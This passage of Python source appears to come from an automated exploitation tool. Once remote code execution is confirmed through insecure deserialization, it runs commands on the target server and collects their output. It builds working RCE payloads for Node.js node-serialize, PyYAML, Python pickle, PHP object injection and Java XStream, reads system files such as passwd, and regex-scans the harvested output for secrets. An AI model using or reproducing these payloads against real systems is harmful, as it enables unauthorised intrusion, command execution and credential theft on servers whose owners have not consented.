        self, url: str, session: aiohttp.ClientSession, finding: DeserResult,
    ) -> str:
        """Execute system commands via confirmed RCE and harvest output.

        Generates language-specific payloads that execute each command
        in _AUTO_EXPLOIT_CMDS and return the output via HTTP callback
        or inline in the response.
        """
        if not finding.rce_confirmed:
            return ""

        technique = finding.technique
        harvested: List[str] = []
        secrets_found: List[str] = []

        for cmd in self._AUTO_EXPLOIT_CMDS:
            try:
                output = await self._execute_cmd_via_deser(
                    url, session, finding, cmd,
                )
                if output:
                    harvested.append(f"$ {cmd}\n{output}")
                    # Extract secrets from output
                    for rx in self._SECRET_RX:
                        for m in rx.finditer(output):
                            secrets_found.append(m.group(0))
            except Exception as exc:
                logger.debug(f"[DESER][Exploit] cmd '{cmd}' error: {exc}")

        result_text = "\n---\n".join(harvested)
        if secrets_found:
            unique_secrets = list(dict.fromkeys(secrets_found))[:20]
            result_text += "\n\n🔑 SECRETS FOUND:\n" + "\n".join(unique_secrets)
            logger.success(
                f"[DESER][Exploit] Extracted {len(unique_secrets)} secrets from {url}"
            )

        if harvested:
            logger.success(
                f"[DESER][Exploit] Harvested output from {len(harvested)} "
                f"commands on {url}"
            )

        return result_text

    async def _execute_cmd_via_deser(
        self, url: str, session: aiohttp.ClientSession,
        finding: DeserResult, cmd: str,
    ) -> str:
        """Execute a single command through the deserialization vector.

        Returns the command output extracted from the response, or empty
        string if execution/extraction failed.
        """
        technique = finding.technique
        canary = uuid.uuid4().hex[:8]

        # Build language-specific RCE payload that outputs between canary markers
        payload = self._build_rce_payload(technique, cmd, canary)
        if not payload:
            return ""

        try:
            if finding.injection_point in ("body", "parameter"):
                if technique == "node_serialize":
                    resp = await self._safe_request(
                        session, "POST", url,
                        data=payload,
                        headers={"Content-Type": "application/json"},
                    )
                elif technique == "yaml_load":
                    resp = await self._safe_request(
                        session, "POST", url,
                        data=payload,
                        headers={"Content-Type": "application/x-yaml"},
                    )
                elif technique in ("java_xstream",):
                    resp = await self._safe_request(
                        session, "POST", url,
                        data=payload,
                        headers={"Content-Type": "application/xml"},
                    )
                elif technique == "python_pickle":
                    parsed = urlparse(url)
                    params = parse_qs(parsed.query, keep_blank_values=True)
                    if params:
                        pname = next(iter(params))
                        test_url = self._build_url_with_param(url, pname, payload, params)
                        resp = await self._safe_request(session, "GET", test_url)
                    else:
                        resp = await self._safe_request(session, "POST", url, data=payload)
                else:
                    parsed = urlparse(url)
                    params = parse_qs(parsed.query, keep_blank_values=True)
                    if params:
                        pname = next(iter(params))
                        test_url = self._build_url_with_param(url, pname, payload, params)
                        resp = await self._safe_request(session, "GET", test_url)
                    else:
                        resp = await self._safe_request(session, "POST", url, data=payload)
            elif finding.injection_point == "cookie":
                resp = await self._safe_request(
                    session, "GET", url, cookies={"session": payload},
                )
            else:
                return ""

            if not resp:
                return ""

            body, status, _ = resp

            # Try to extract output between canary markers
            pattern = re.compile(re.escape(canary) + r'(.*?)' + re.escape(canary), re.DOTALL)
            m = pattern.search(body)
            if m:
                return m.group(1).strip()[:1000]

            # Fallback: look for known command output patterns
            if cmd == "id" and re.search(r'uid=\d+\(', body):
                m2 = re.search(r'(uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\).*?)(?:\n|<|$)', body)
                return m2.group(1).strip() if m2 else ""
            if cmd == "whoami" and re.search(r'\b(?:root|www-data|nobody|apache|nginx|node)\b', body):
                m2 = re.search(r'\b(root|www-data|nobody|apache|nginx|node|ubuntu|ec2-user)\b', body)
                return m2.group(1) if m2 else ""
            if "passwd" in cmd and "root:x:0:0" in body:
                start = body.find("root:x:0:0")
                return body[start:start + 500].strip()

        except Exception as exc:
            logger.debug(f"[DESER][Exploit] Execution error for '{cmd}': {exc}")

        return ""

    def _build_rce_payload(self, technique: str, cmd: str, canary: str) -> str:
        """Build a language-specific RCE payload that executes `cmd`
        and wraps output in canary markers for extraction."""

        if technique == "node_serialize":
            # Node.js child_process.execSync
            escaped_cmd = cmd.replace("'", "\\'").replace('"', '\\"')
            sq = "'"  # Single quote (can't use backslash in f-string expr)
            payload_json = (
                '{{"rce":"_$$ND_FUNC$$_function(){{const cp=require({sq}child_process{sq});'
                'try{{var o=cp.execSync({sq}{escaped_cmd}{sq}).toString();'
                'return {sq}{canary}{sq}+o+{sq}{canary}{sq}}}catch(e){{return {sq}{sq}}}}})()"}}'
            ).format(sq=sq, escaped_cmd=escaped_cmd, canary=canary)
            return payload_json

        elif technique == "yaml_load":
            # Python os.popen() via YAML
            return (
                f"!!python/object/apply:os.popen [\"{cmd}\"]\n"
            )

        elif technique == "python_pickle":
            # Build a pickle that executes cmd and returns output
            # Using protocol 0 text format for reliability
            pickle_payload = (
                f"cos\nsystem\n(S\"{cmd}\"\ntR."
            )
            return base64.b64encode(pickle_payload.encode("latin-1")).decode()

        elif technique == "php_serial":
            # PHP system() via crafted object
            escaped = cmd.replace('"', '\\"')
            return f'O:8:"Exploitx":1:{{s:3:"cmd";s:{len(escaped)}:"{escaped}";}}'

        elif technique in ("java_serial", "java_xstream"):
            # Java Runtime.exec — simplified command
            escaped = cmd.replace('"', '&quot;').replace("'", "&apos;")
            return (
                f'<sorted-set><string>test</string><dynamic-proxy>'
                f'<interface>java.lang.Comparable</interface>'
                f'<handler class="java.beans.EventHandler">'
                f'<target class="java.lang.ProcessBuilder">'
                f'<command><string>/bin/sh</string><string>-c</string>'
                f'<string>{escaped}</string></command>'
                f'</target><action>start</action></handler>'
                f'</dynamic-proxy></sorted-set>'
            )

        return ""